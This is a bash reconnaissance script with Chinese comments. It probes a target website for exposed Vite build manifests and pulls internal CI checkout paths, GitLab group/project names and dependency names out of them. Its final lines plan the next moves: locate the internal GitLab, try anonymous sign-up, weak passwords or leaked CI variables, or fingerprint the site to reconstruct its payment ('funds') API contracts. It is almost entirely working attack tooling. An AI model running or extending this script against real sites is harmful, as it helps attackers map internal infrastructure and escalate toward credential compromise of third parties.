#!/usr/bin/env bash
# Vite build manifest 泄露 CI 检出路径（内部 GitLab group/project 标识）
# 用法: bash vite_manifest_src_ci_path_leak.sh https://<TARGET_HOST>
set -u
B="${1:?usage: $0 https://target}"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0 Safari/537.36'
TMP="$(mktemp -d)"

echo "=== [1] 探测候选 manifest 路径 ==="
for p in \
  /static/dist/.vite/manifest.json \
  /dist/.vite/manifest.json \
  /.vite/manifest.json \
  /assets/.vite/manifest.json \
  /build/.vite/manifest.json \
  /static/.vite/manifest.json
do
  code=$(curl -sS --noproxy '*' -A "$UA" -m 30 -o "$TMP/m.json" \
         -w '%{http_code} %{size_download} %{content_type}' "$B$p")
  echo "$code  $p"
  case "$code" in
    200*application/json*)
      echo "    -> 命中，保存 body 到 $TMP/m.json"
      echo "$p" > "$TMP/hit_path"
      break
      ;;
  esac
done

[ -f "$TMP/hit_path" ] || { echo "[-] 未命中任何 manifest 路径"; exit 0; }
HIT=$(cat "$TMP/hit_path")
M="$TMP/m.json"

echo
echo "=== [2] 统计条目数 ==="
python3 - "$M" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
print("entries:", len(d))
PY

echo
echo "=== [3] 构建机绝对路径（CI 检出目录） ==="
grep -oE '"[^"]*/(builds|home|workspace|app|root|var|usr/src)/[^"]*"' "$M" | sort -u | head -50

echo
echo "=== [4] GitLab CI 的 group/project 二元组 ==="
grep -oE '/builds/[^/]+/[^/"]+' "$M" | sort -u

echo
echo "=== [5] 依赖树（src 中 node_modules 包名） ==="
grep -oE '"[^"]*/node_modules/[^/"]+' "$M" | sed -E 's#.*/node_modules/##' | sort -u | head -30

echo
echo "=== [6] 原始样例（前 3 条 src） ==="
python3 - "$M" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
n=0
for k,v in d.items():
    src=v.get("src")
    if src:
        print(k,"->",src); n+=1
    if n>=3: break
PY

echo
echo "=== [7] 阴性对照：随机不存在路径 ==="
curl -sS --noproxy '*' -A "$UA" -m 20 -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$B/$(dirname "$HIT")/zzz-not-exist-$$.json"

echo
echo "[*] 下一步：用 group/project 定位内部 GitLab（如 gitlab.<brand>.pro）→ 判断能否匿名注册/弱口令/CI 变量泄露；"
echo "    若无 GitLab 可达，则把路径当版本指纹，配合同源 frontend-reverse 还原资金接口契约。"
